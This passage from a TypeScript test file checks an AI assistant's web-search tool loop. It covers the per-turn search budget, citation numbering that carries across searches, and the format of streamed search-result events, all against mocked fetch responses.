      const processed = makeProcessed([webSearchToolDef()]);
      // Two searches of this turn already ran before it paused for approval.
      processed.llmRequest.messages = [
        ...completedSearchTurn('earlier one', 'https://news.example/one', 'One'),
        ...completedSearchTurn('earlier two', 'https://news.example/two', 'Two').slice(1),
      ] as never;

      const output = await collect(runToolLoop(processed, { approvalMode: 'auto' }));

      // Budget is three per turn, two are spent, so exactly one more search runs.
      const searchRequests = fetchMock.mock.calls.filter(([url]) =>
        String(url).includes('api.perplexity.ai'),
      );
      expect(searchRequests).toHaveLength(1);
      expect(output).toContain(`this turn has already run its ${WEB_SEARCH_MAX_CALLS_PER_TURN}`);
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('continues the citation numbering across searches so [n] names one page for the whole turn', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(toolCallStream('web_search', { query: 'first' }, 'call_number_1'))
      .mockResolvedValueOnce(toolCallStream('web_search', { query: 'second' }, 'call_number_2'))
      .mockResolvedValueOnce(finalAnswerStream('Done. [1][2]'));

    let call = 0;
    const fetchMock = vi.fn(async () => {
      call += 1;
      const results =
        call === 1
          ? [{ title: 'First Page', url: 'https://news.example/first', snippet: 'one' }]
          : [
              { title: 'First Page', url: 'https://news.example/first', snippet: 'one' },
              { title: 'Second Page', url: 'https://news.example/second', snippet: 'two' },
            ];
      return new Response(JSON.stringify({ results }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      });
    });
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const output = await collect(
        runToolLoop(makeProcessed([webSearchToolDef()]), { approvalMode: 'auto' }),
      );

      const toolResults = output
        .split('\n')
        .filter((line) => line.startsWith('data: {'))
        .map(
          (line) =>
            JSON.parse(line.slice('data: '.length)) as {
              choices?: Array<{ delta?: { x_tool_result?: { name?: string; content?: string } } }>;
            },
        )
        .flatMap((payload) => {
          const result = payload.choices?.[0]?.delta?.x_tool_result;
          return result?.name === 'web_search' && typeof result.content === 'string'
            ? [result.content]
            : [];
        });

      expect(toolResults).toHaveLength(2);
      expect(toolResults[1]).toContain('1. First Page');
      expect(toolResults[1]).toContain('2. Second Page');
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('searchResultsEvent emits the research-loop-compatible shape: no tool field, snippet as encrypted_content', () => {
    const line = searchResultsEvent(
      [
        { url: 'https://a.example/', title: 'A', snippet: 'snip a' },
        { url: 'https://b.example/', title: 'B' },
      ],
      'test-model',
    );
    const parsed = JSON.parse(line.replace(/^data: /, '').trim()) as {
      choices: Array<{ delta: { x_search_results: Record<string, unknown> } }>;
    };
    const block = parsed.choices[0]!.delta.x_search_results;
    expect(block['tool']).toBeUndefined();
    expect(block['content']).toEqual([
      {
        type: 'web_search_result',
        url: 'https://a.example/',
        title: 'A',
        encrypted_content: 'snip a',
        position: 1,
      },
      {
        type: 'web_search_result',
        url: 'https://b.example/',
        title: 'B',
        encrypted_content: '',
        position: 2,
      },
    ]);
  });
});
